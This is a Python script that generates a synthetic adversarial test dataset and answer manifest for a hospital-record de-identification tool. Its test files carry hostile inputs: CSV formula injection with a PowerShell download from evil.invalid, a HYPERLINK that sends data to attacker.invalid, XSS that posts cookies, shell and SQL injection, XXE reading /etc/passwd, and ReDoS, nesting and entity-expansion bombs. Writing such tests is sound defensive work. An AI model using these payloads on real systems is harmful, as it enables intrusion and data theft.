#!/usr/bin/env python3
"""
Secret Wards Adversarial, Edge-Case & Security Stress-Test Dataset Generator.

Generates synthetic (100% fake) hospital records designed to expose loopholes,
boundary errors, buffer/memory exhaustion vectors, integer overflows/injections,
input sanitization flaws, and multilingual/privacy edge cases missing from dev/.
"""

import base64
import csv
import gzip
import hashlib
import io
import json
import os
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent
INPUT_DIR = BASE_DIR / "input"


def ensure_dir(p: Path) -> None:
    p.mkdir(parents=True, exist_ok=True)


def write_bytes_and_record(manifest: list, rel_path: str, data: bytes, meta: dict) -> None:
    out_path = INPUT_DIR / rel_path
    ensure_dir(out_path.parent)
    out_path.write_bytes(data)
    manifest.append({
        "path": rel_path,
        "sha256": hashlib.sha256(data).hexdigest(),
        "size_bytes": len(data),
        **meta,
    })


def build_security_overflow(manifest: list) -> None:
    # 1. Mega single-line note (2 MB, no newlines) with PII buried at 1 MB and EOF
    prefix = "BP 120/80, Pulse 76, Tab Paracetamol 500mg SOS. " * 22000  # ~1.05 MB
    buried_mid = " Patient: CANARY-MEGALINE-01 Rajeshwari Devi, Mob +91-9811223344, Aadhaar 4512 8899 1023. "
    suffix = "SpO2 98%, RBS 110 mg/dL, Advise hydration. " * 20000
    buried_end = " Contact S/o Mohan Lal at 9988776655."
    mega_bytes = (prefix + buried_mid + suffix + buried_end).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "security_overflow/mega_line_note.txt",
        mega_bytes,
        {
            "category": "buffer_overflow_mega_line",
            "expect": "sanitize_or_quarantine",
            "traps": ["single_line_2mb", "pii_at_1mb_offset", "pii_at_eof"],
            "canaries": ["CANARY-MEGALINE-01", "Rajeshwari Devi", "9811223344", "4512 8899 1023", "Mohan Lal", "9988776655"],
        },
    )

    # 2. Oversized CSV fields (65,536-byte name, 128 KB notes)
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["UHID", "PatientName", "Age", "Phone", "Aadhaar", "Diagnosis", "Notes"])
    huge_name = ("A" * 65490) + " Ramesh Kumar"
    huge_notes = ("K/C/O Hypertension. " * 6400) + " Attendant: CANARY-64K Sunita Devi 9876501234"
    w.writerow(["ADV-OVF-001", huge_name, "47", "9876543210", "397205839628", "I10 Essential hypertension", huge_notes])
    w.writerow(["ADV-OVF-002", "Geeta\x00HiddenSuffix", "52", "9123456789", "445566778899", "A90 Dengue fever", "Normal row after 64KB row"])
    write_bytes_and_record(
        manifest,
        "security_overflow/oversized_name_64k.csv",
        buf.getvalue().encode("utf-8"),
        {
            "category": "buffer_overflow_oversized_cell",
            "expect": "sanitize_or_quarantine",
            "traps": ["64kb_name_field", "128kb_notes_field", "nul_byte_truncation"],
            "canaries": ["Ramesh Kumar", "CANARY-64K", "Sunita Devi", "9876501234", "Geeta\x00HiddenSuffix"],
        },
    )

    # 3. ReDoS (Catastrophic regex backtracking) payloads mixed with real PII
    redos_text = "\n".join([
        "OPD RECORD - ReDoS Stress Test",
        "Phone field noise: " + ("+91-" * 800) + "9876543210",
        "Repeated alpha before digit: " + ("a" * 8000) + "!",
        "Repeated doctor prefix: " + ("Dr. " * 1500) + "Ramesh Verma (Patient UHID-ADV-991)",
        "Repeated dose pattern: " + ("1-0-" * 1200) + "1 Tab Dolo 650mg",
        "Repeated Aadhaar-like blocks: " + ("1234 " * 1000) + "CANARY-REDOS-99 4567 8901 2345",
    ]).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "security_overflow/redos_catastrophic.txt",
        redos_text,
        {
            "category": "redos_regex_dos",
            "expect": "sanitize_within_timeout",
            "traps": ["catastrophic_backtracking", "nested_quantifier_phone", "repeated_dr_prefix"],
            "canaries": ["9876543210", "UHID-ADV-991", "CANARY-REDOS-99", "4567 8901 2345"],
        },
    )

    # 4. 10,000-level nested JSON (exceeds Python default recursion limit 1000)
    depth = 10000
    inner = json.dumps({
        "patient_name": "CANARY-DEEP-10K",
        "phone": "9001122334",
        "diagnosis": "A90 Dengue fever",
    })
    deep_json = ('{"level":' * depth) + inner + ("}" * depth)
    write_bytes_and_record(
        manifest,
        "security_overflow/deep_nesting_10000.json",
        deep_json.encode("utf-8"),
        {
            "category": "stack_overflow_recursion_bomb",
            "expect": "quarantine",
            "traps": ["10000_level_json_nesting", "recursion_error_crash", "buried_canary"],
            "canaries": ["CANARY-DEEP-10K", "9001122334"],
        },
    )

    # 5. XML Billion Laughs + XXE injection with embedded PII
    xxe_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE lolz [\n'
        '  <!ENTITY lol "lol">\n'
        '  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">\n'
        '  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">\n'
        '  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">\n'
        '  <!ENTITY xxe SYSTEM "file:///etc/passwd">\n'
        ']>\n'
        '<ClinicalDocument>\n'
        '  <patient><name>CANARY-XXE-01 Arvind Mishra</name><aadhaar>778899001122</aadhaar></patient>\n'
        '  <payload>&lol4;</payload>\n'
        '  <leak>&xxe;</leak>\n'
        '</ClinicalDocument>\n'
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "security_overflow/billion_laughs_xxe.xml",
        xxe_xml,
        {
            "category": "xml_entity_expansion_xxe",
            "expect": "quarantine",
            "traps": ["billion_laughs", "xxe_file_read", "pii_in_xml"],
            "canaries": ["CANARY-XXE-01", "Arvind Mishra", "778899001122"],
        },
    )

    # 6. Wide schema CSV (5,000 columns) with PII in the 4,999th column
    cols = [f"lab_val_{i}" for i in range(4998)] + ["col_4998_Aadhaar", "col_4999_PatientName"]
    row = ["12.4" for _ in range(4998)] + ["554433221100", "CANARY-WIDECOL Kavita Joshi"]
    wide_csv = (",".join(cols) + "\n" + ",".join(row) + "\n").encode("utf-8")
    write_bytes_and_record(
        manifest,
        "security_overflow/wide_schema_5000cols.csv",
        wide_csv,
        {
            "category": "wide_schema_dos",
            "expect": "sanitize_or_quarantine",
            "traps": ["5000_columns", "pii_at_tail_column"],
            "canaries": ["554433221100", "CANARY-WIDECOL", "Kavita Joshi"],
        },
    )


def build_integer_boundaries(manifest: list) -> None:
    # 1. Integer overflow/underflow, NaN/Inf, scientific notation Aadhaar, negative stay, leap dates
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["UHID", "PatientName", "Age", "Phone", "Aadhaar", "AdmitDate", "DischargeDate", "WardDays", "Diagnosis"])
    rows = [
        ["ADV-INT-01", "CANARY-INT32-MAX Suresh Yadav", "2147483647", "9876543210", "397205839628", "29/02/2024", "05/03/2024", "5", "A90 Dengue fever"],
        ["ADV-INT-02", "Kiran Negi", "-2147483648", "+91-0000000000", "3.97205839628e+11", "29/02/1999", "01/03/1999", "-1", "J18.9 Pneumonia"],
        ["ADV-INT-03", "Deepak Rawat", "9223372036854775807", "99999999999999999999", "000000000000", "1970-01-01", "2038-01-19", "24855", "E11.9 Type 2 DM"],
        ["ADV-INT-04", "Meena Kumari", "18446744073709551615", "919876543210", "999999999999", "2026-05-10", "2026-05-01", "-9", "I10 Hypertension"],
        ["ADV-INT-05", "Farhan Khan", "NaN", "Infinity", "-Infinity", "31/04/2026", "9999-12-31", "0", "A01.0 Typhoid"],
        ["ADV-INT-06", "Pooja Tiwari", "-1", "0x24cb016ea", "0x5c7f33a1bc", "00/00/0000", "32/13/2026", "999999", "E27.1 Addison's disease"],
        ["ADV-INT-07", "Ritu Saxena", "0", "7000000001", "112233445566", "1900-01-01", "1900-01-10", "9", "Neonatal jaundice"],
        ["ADV-INT-08", "Harbans Lal", "150", "8888888888", "665544332211", "2026-01-01", "2026-01-01", "0", "R50.9 Fever"],
    ]
    w.writerows(rows)
    write_bytes_and_record(
        manifest,
        "integer_boundaries/int_boundary_patients.csv",
        buf.getvalue().encode("utf-8"),
        {
            "category": "integer_overflow_and_date_boundaries",
            "expect": "sanitize",
            "traps": [
                "int32_max_min",
                "int64_max_uint64_max",
                "scientific_notation_aadhaar",
                "nan_infinity_age_phone",
                "invalid_leap_date_29_02_1999",
                "y2k38_epoch_dates",
                "negative_length_of_stay",
                "age_0_and_150_boundaries",
            ],
            "canaries": ["CANARY-INT32-MAX", "Suresh Yadav", "Kiran Negi", "Deepak Rawat", "Meena Kumari", "Farhan Khan", "Pooja Tiwari", "Ritu Saxena", "Harbans Lal"],
        },
    )

    # 2. JSON numeric edge cases: non-RFC8259 NaN/Inf, > MAX_SAFE_INTEGER, scientific PIN
    raw_json_edge = (
        '{\n'
        '  "system": "LegacyBilling",\n'
        '  "records": [\n'
        '    {\n'
        '      "internal_seq": 9007199254740993,\n'
        '      "uhid": 9223372036854775808,\n'
        '      "patient_name": "CANARY-JSON-INT Anil Kapoor",\n'
        '      "age": -2147483649,\n'
        '      "pin_float": 2.26001e5,\n'
        '      "bill_amount": NaN,\n'
        '      "balance": Infinity,\n'
        '      "aadhaar_huge": 1e309\n'
        '    }\n'
        '  ]\n'
        '}\n'
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "integer_boundaries/json_numeric_edge.json",
        raw_json_edge,
        {
            "category": "json_integer_precision_and_nan",
            "expect": "sanitize_or_quarantine",
            "traps": ["js_max_safe_int_exceeded", "non_rfc_nan_infinity", "overflow_1e309", "scientific_pin"],
            "canaries": ["CANARY-JSON-INT", "Anil Kapoor"],
        },
    )


def build_sanitization_injections(manifest: list) -> None:
    # 1. CSV Formula / DDE Injection + unescaped quotes/newlines/shifted columns
    csv_injection = (
        'UHID,PatientName,Address,Phone,Remarks\n'
        'ADV-INJ-01,"=cmd|\'/C calc\'!A0","Mohalla Bazar, Lucknow",9810011223,"Formula DDE injection"\n'
        'ADV-INJ-02,"+cmd|\'/C powershell IEX(wget http://evil.invalid)\'!A0","H.No 12, Sitapur",9810011224,"Plus formula"\n'
        'ADV-INJ-03,"-2+3+cmd|\'/C calc\'!A0","Near Mandir, Hardoi",9810011225,"Minus formula"\n'
        'ADV-INJ-04,"@SUM(1+1)*cmd|\'/C calc\'!A0","Village Rampur",9810011226,"At-sign formula"\n'
        'ADV-INJ-05,"=HYPERLINK(""http://attacker.invalid/?s=""&D2,""Ramesh Sharma"")","226001",9810011227,"Exfil formula with PII"\n'
        'ADV-INJ-06,"=CONCAT(""CANARY-FORMULA "", ""Priya Nair"")","Bahraich",9810011228,"Split PII inside Excel formula"\n'
        'ADV-INJ-07,Unquoted,Comma,In,Address,Shifted,9810011229,Column shift attack\n'
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "sanitization_injections/csv_formula_injection.csv",
        csv_injection,
        {
            "category": "csv_formula_dde_and_column_shift",
            "expect": "sanitize",
            "traps": ["dde_equals_cmd", "plus_minus_at_formulas", "hyperlink_exfil", "concat_split_pii", "unquoted_comma_column_shift"],
            "canaries": ["Ramesh Sharma", "CANARY-FORMULA", "Priya Nair", "9810011223", "9810011229"],
        },
    )

    # 2. Prototype pollution + Duplicate JSON keys hiding PII in 2nd key
    proto_dup = (
        '{\n'
        '  "__proto__": {"isAdmin": true, "patient": "CANARY-PROTO-POLLUTE"},\n'
        '  "constructor": {"prototype": {"uhid": "JJH-9999999"}},\n'
        '  "visits": [\n'
        '    {\n'
        '      "visit_id": "V-100",\n'
        '      "patient_name": "Anonymous Patient",\n'
        '      "patient_name": "CANARY-DUPKEY Anita Verma",\n'
        '      "phone": "0000000000",\n'
        '      "phone": "9871234560",\n'
        '      "diagnosis": "A90 Dengue fever"\n'
        '    }\n'
        '  ]\n'
        '}\n'
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "sanitization_injections/prototype_pollution_dupkeys.json",
        proto_dup,
        {
            "category": "json_prototype_pollution_duplicate_keys",
            "expect": "sanitize",
            "traps": ["__proto__", "constructor_prototype", "duplicate_json_key_shadowing"],
            "canaries": ["CANARY-PROTO-POLLUTE", "JJH-9999999", "CANARY-DUPKEY", "Anita Verma", "9871234560"],
        },
    )

    # 3. Null byte, format strings, SQLi, XSS, Command Injection, CRLF Log Injection, ANSI escapes
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["UHID", "PatientName", "Complaint", "Notes"])
    w.writerow(["ADV-SAN-01", "Ramesh\x00Kumar", "C/O fever", "%s%s%s%n%x %p format string probe"])
    w.writerow(["ADV-SAN-02", "Sita'; DROP TABLE patients; --", "C/O cough", "\" OR 1=1 -- SQLi in name"])
    w.writerow(["ADV-SAN-03", "<script>fetch('http://evil.invalid/'+document.cookie)</script>", "C/O pain", "<img src=x onerror=alert(1)>"])
    w.writerow(["ADV-SAN-04", "$(cat /etc/passwd) && id", "C/O headache", "`whoami` ; rm -rf /tmp/test"])
    w.writerow([
        "ADV-SAN-05",
        "CANARY-LOGFORGE Manoj Tiwari",
        "Fever",
        "Normal line\r\n{\"file\":\"sanitized/fake.csv\",\"patient\":\"ADMIN\"}\x1b[2J\x1b[31mANSI_SPOOF",
    ])
    write_bytes_and_record(
        manifest,
        "sanitization_injections/null_byte_format_sqli.csv",
        buf.getvalue().encode("utf-8"),
        {
            "category": "injection_and_log_forging",
            "expect": "sanitize",
            "traps": ["nul_byte", "c_format_specifiers", "sqli", "xss", "os_cmd_injection", "crlf_jsonl_injection", "ansi_terminal_escape"],
            "canaries": ["Ramesh\x00Kumar", "CANARY-LOGFORGE", "Manoj Tiwari"],
        },
    )

    # 4. Unicode obfuscation: Zero-width space/joiner, RLO U+202E, Cyrillic homoglyphs, Devanagari digits & nukta
    unicode_note = (
        "WARD NOTE - UNICODE ADVERSARIAL\n"
        "1. Zero-width space in phone: Mob 98\u200b765\u200b432\u200b10 (Patient: S\u200bu\u200br\u200be\u200bs\u200bh P\u200ba\u200bt\u200be\u200bl)\n"
        "2. Zero-width joiner in Hindi: नाम: मोह\u200dम्मद आर\u200dिफ, ग्राम: मोहनग\u200dंज\n"
        "3. BiDi RLO override: Patient ID \u202e3210987654\u202c (CANARY-BIDI-01)\n"
        "4. Cyrillic homoglyphs in Latin name: R\u0430m\u0435sh Sh\u0430rm\u0430 (U+0430 a, U+0435 e)\n"
        "5. Devanagari digits: मो० ९८७६५४३२१०, आधार ३९७२ ०५८३ ९६२८, आयु ४७ वर्ष\n"
        "6. Nukta NFC vs NFD: क़ासिम अली (U+0958) vs क\u093cासिम अली (U+0915+U+093C)\n"
        "7. Clinical intact: Tab Metformin 500mg 1-0-1 x 30 days, HbA1c 7.4%\n"
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "sanitization_injections/unicode_obfuscation_traps.txt",
        unicode_note,
        {
            "category": "unicode_evasion_homoglyph_bidi",
            "expect": "sanitize",
            "traps": ["zwsp_phone_name", "zwj_devanagari", "bidi_rlo_u202e", "cyrillic_homoglyphs", "devanagari_digits", "nukta_nfc_nfd"],
            "canaries": ["9876543210", "Suresh Patel", "मोहम्मद आरिफ", "CANARY-BIDI-01", "397205839628", "क़ासिम अली"],
        },
    )

    # 5. Path traversal filename + metadata + JSON key PII
    trav_json = json.dumps({
        "_export_meta": {
            "source_path": "../../../../etc/passwd%00.json",
            "windows_path": "..\\..\\Windows\\System32\\config\\SAM\\Deepak_Verma_019283.csv",
            "url_encoded": "%2e%2e%2f%2e%2e%2fsecret%2fCANARY-TRAV-01",
        },
        "Deepak_Verma_9811002233": {
            "bp": "130/85",
            "diagnosis": "I10 Essential hypertension",
        },
    }, indent=2).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "sanitization_injections/.._.._traversal_Deepak_Verma.json",
        trav_json,
        {
            "category": "path_traversal_and_json_key_pii",
            "expect": "sanitize",
            "traps": ["dotdot_filename", "pii_in_filename", "null_byte_path", "pii_in_json_key", "url_encoded_traversal"],
            "canaries": ["Deepak Verma", "CANARY-TRAV-01", "9811002233", "019283"],
        },
    )

    # 6. FHIR R4 Bundle with PII hidden in text.div XHTML and contained resource + extension
    fhir_trap = {
        "resourceType": "Bundle",
        "id": "adv-fhir-trap-001",
        "type": "document",
        "entry": [
            {
                "fullUrl": "urn:uuid:11111111-1111-4111-8111-111111111111",
                "resource": {
                    "resourceType": "Patient",
                    "id": "pat-1",
                    "text": {
                        "status": "generated",
                        "div": "<div xmlns=\"http://www.w3.org/1999/xhtml\"><p>CANARY-FHIR-XHTML Rekha Devi, W/o Shyam Lal, Mob 9112233445</p></div>",
                    },
                    "extension": [
                        {
                            "url": "https://nrces.in/ndhm/fhir/r4/StructureDefinition/raw-aadhaar",
                            "valueString": "889977665544",
                        }
                    ],
                    "contained": [
                        {
                            "resourceType": "RelatedPerson",
                            "id": "rel-1",
                            "name": [{"text": "Shyam Lal"}],
                            "telecom": [{"system": "phone", "value": "9112233446"}],
                        }
                    ],
                    "gender": "female",
                    "birthDate": "1979-08-14",
                },
            }
        ],
    }
    write_bytes_and_record(
        manifest,
        "sanitization_injections/fhir_xhtml_contained_trap.json",
        json.dumps(fhir_trap, indent=2).encode("utf-8"),
        {
            "category": "fhir_xhtml_extension_contained",
            "expect": "sanitize",
            "traps": ["fhir_text_div_xhtml", "fhir_extension_aadhaar", "fhir_contained_related_person"],
            "canaries": ["CANARY-FHIR-XHTML", "Rekha Devi", "Shyam Lal", "9112233445", "889977665544", "9112233446"],
        },
    )


def build_privacy_nlp_loopholes(manifest: list) -> None:
    # 1. Double-encoded attachments (gzip+base64, double-base64, hex-encoded, URL-encoded)
    inner_payload = json.dumps({"patient": "CANARY-GZIP-B64 Tariq Siddiqui", "aadhaar": "667788990011", "phone": "9818181818"}).encode("utf-8")
    gz_b64 = base64.b64encode(gzip.compress(inner_payload)).decode("ascii")
    double_b64 = base64.b64encode(base64.b64encode(b"Patient: CANARY-2XB64 Nisha Gupta, Mob 9717171717")).decode("ascii")
    hex_pii = b"Patient: CANARY-HEX Devendra Singh, PAN ABCDE1234F".hex()
    att_json = {
        "doc_type": "multi_layer_attachment",
        "gzip_base64": gz_b64,
        "double_base64": double_b64,
        "hex_payload": hex_pii,
        "url_encoded": "name%3DCANARY-URL%20Pooja%20Bhatt%26mob%3D9654321098",
    }
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/double_encoded_attachments.json",
        json.dumps(att_json, indent=2).encode("utf-8"),
        {
            "category": "multi_layer_encoding_evasion",
            "expect": "sanitize_or_quarantine",
            "traps": ["gzip_plus_base64", "double_base64", "hex_encoded_pii", "url_encoded_pii"],
            "canaries": ["CANARY-GZIP-B64", "Tariq Siddiqui", "CANARY-2XB64", "Nisha Gupta", "CANARY-HEX", "ABCDE1234F", "CANARY-URL", "Pooja Bhatt"],
        },
    )

    # 2. Doctor-Patient name collision + Meaning Trap + Clinical Integrity
    collision_note = (
        "DISCHARGE SUMMARY - WARD 4\n"
        "Attending Physician: Dr. Rajesh Verma (MD Medicine, Reg No. MCI-44120)\n"
        "Patient Name: Rajesh Verma (Age 47 Yrs/M, UHID: JJH-0099881, Mob: 9812345670)\n"
        "Attendant: C/O Kamla Verma (Mother), H.No. 42, Mohalla Chowk, Sitapur\n"
        "Chief Complaints: C/O chest pain x 3 days, C/O breathlessness\n"
        "Past History: K/C/O Parkinson's disease x 5 yrs, H/O Hodgkin's lymphoma (remission)\n"
        "Allergy: Penicillin. Lot #9876543210 (Vaccine batch - NOT a phone number)\n"
        "Rx:\n"
        "1. Tab Dolo 650 mg 1-0-1 x 5 days\n"
        "2. Tab Ramipril 5 mg OD x 30 days\n"
        "3. Inj Insulin Human Mixtard 10-0-10 SC before meals\n"
        "Note: Rajesh Verma sahab ko chutti ke baad Dr. Rajesh Verma se 7 din mein milna hai.\n"
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/doctor_patient_collision.txt",
        collision_note,
        {
            "category": "doctor_patient_homonym_and_meaning_trap",
            "expect": "sanitize",
            "traps": [
                "doctor_shares_name_with_patient",
                "co_complaint_vs_care_of",
                "eponymous_diseases_parkinsons_hodgkins",
                "lot_number_10_digits_vs_phone",
                "dose_1_0_1_and_10_0_10",
            ],
            "must_keep": ["Dr. Rajesh Verma", "Parkinson's disease", "Hodgkin's lymphoma", "Dolo 650 mg", "1-0-1", "Ramipril 5 mg", "10-0-10", "Lot #9876543210"],
            "must_remove": ["Rajesh Verma (Age", "Rajesh Verma sahab", "JJH-0099881", "9812345670", "Kamla Verma", "H.No. 42", "Mohalla Chowk"],
        },
    )

    # 3. Homonym Twins (MUST NOT MERGE) + k=1 Rare Disease Re-identification Trap
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["HospitalID", "Name", "Sex", "Age", "Relative", "Village", "District", "PIN", "AdmitDate", "DischargeDate", "Diagnosis"])
    # Twin A & Twin B: same name, age, sex, village, district, PIN — different relative and UHID -> MUST NOT MERGE
    w.writerow(["SNJ/26/100001", "Sunita Devi", "F", "47", "W/o Ramesh Yadav", "Mohanganj", "Sitapur", "261141", "2026-04-01", "2026-04-04", "A90 Dengue fever"])
    w.writerow(["JJH-0088112", "Sunita Devi", "F", "47", "W/o Mahesh Verma", "Mohanganj", "Sitapur", "261141", "2026-06-12", "2026-06-15", "J06.9 Acute URI"])
    # k=1 Rare Re-identification Trap: 88/F, tiny village, exact 9-day stay, rare diagnosis
    w.writerow(["SNJ/26/100099", "Shanti Devi", "F", "88", "W/o late Hariram", "Kamlapur Khurd", "Sitapur", "261141", "2026-03-10", "2026-03-19", "E27.1 Addison's disease; E75.2 Gaucher disease"])
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/homonym_twins_and_rare_k1.csv",
        buf.getvalue().encode("utf-8"),
        {
            "category": "homonym_false_merge_and_k1_reid_trap",
            "expect": "sanitize",
            "traps": ["homonym_same_name_age_village_different_relative", "k1_rare_disease_88yo_9day_stay"],
            "canaries": ["Sunita Devi", "Ramesh Yadav", "Mahesh Verma", "Shanti Devi", "Hariram", "Kamlapur Khurd"],
        },
    )

    # 4. Legacy encodings: UTF-16BE with BOM & Windows-1252 smart quotes/currency
    utf16be_tsv = (
        "UHID\tName\tAge\tPhone\tNotes\r\n"
        "ADV-ENC-01\tKamlesh Chauhan\t54\t9822334455\tC/O fever x 4 days\r\n"
    ).encode("utf-16-be")
    utf16be_with_bom = b"\xfe\xff" + utf16be_tsv
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/legacy_utf16be.tsv",
        utf16be_with_bom,
        {
            "category": "encoding_utf16be_bom",
            "expect": "sanitize",
            "traps": ["utf16be_bom", "crlf_line_endings"],
            "canaries": ["Kamlesh Chauhan", "9822334455"],
        },
    )

    cp1252_text = (
        "LEGACY EXPORT \x96 CLINIC NOTE\r\n"
        "Patient: \x93Bhavna Saxena\x94, Age 36/F, Mob 9899887766\r\n"
        "Fee: \x80 500 \x97 BP 118/76, SpO2 99%\r\n"
    ).encode("cp1252", errors="replace")
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/legacy_cp1252_smartquotes.txt",
        cp1252_text,
        {
            "category": "encoding_cp1252_non_utf8",
            "expect": "sanitize",
            "traps": ["cp1252_smart_quotes_0x93_0x94", "cp1252_euro_0x80_emdash_0x97"],
            "canaries": ["Bhavna Saxena", "9899887766"],
        },
    )


def build_attacker_probe() -> None:
    probes = [
        {"target": "Shanti Devi", "age": 88, "sex": "F", "village": "Kamlapur Khurd", "district": "Sitapur", "stay_days": 9, "rare_dx": "Gaucher disease"},
        {"target": "Sunita Devi (Twin A)", "age": 47, "sex": "F", "relative": "Ramesh Yadav", "village": "Mohanganj", "district": "Sitapur"},
        {"target": "Sunita Devi (Twin B)", "age": 47, "sex": "F", "relative": "Mahesh Verma", "village": "Mohanganj", "district": "Sitapur"},
        {"target": "Rajesh Verma (Patient vs Dr)", "age": 47, "sex": "M", "uhid": "JJH-0099881", "district": "Sitapur"},
    ]
    p = BASE_DIR / "attacker_probe.jsonl"
    p.write_text("\n".join(json.dumps(x) for x in probes) + "\n", encoding="utf-8")


def main() -> None:
    ensure_dir(INPUT_DIR)
    manifest = []
    build_security_overflow(manifest)
    build_integer_boundaries(manifest)
    build_sanitization_injections(manifest)
    build_privacy_nlp_loopholes(manifest)
    build_attacker_probe()

    manifest_path = BASE_DIR / "truth_manifest.json"
    manifest_path.write_text(json.dumps({
        "schema": "secret-wards-adversarial/1",
        "file_count": len(manifest),
        "files": manifest,
    }, indent=2, ensure_ascii=False), encoding="utf-8")
    print(f"Generated {len(manifest)} adversarial test files in {INPUT_DIR}")


if __name__ == "__main__":
    main()
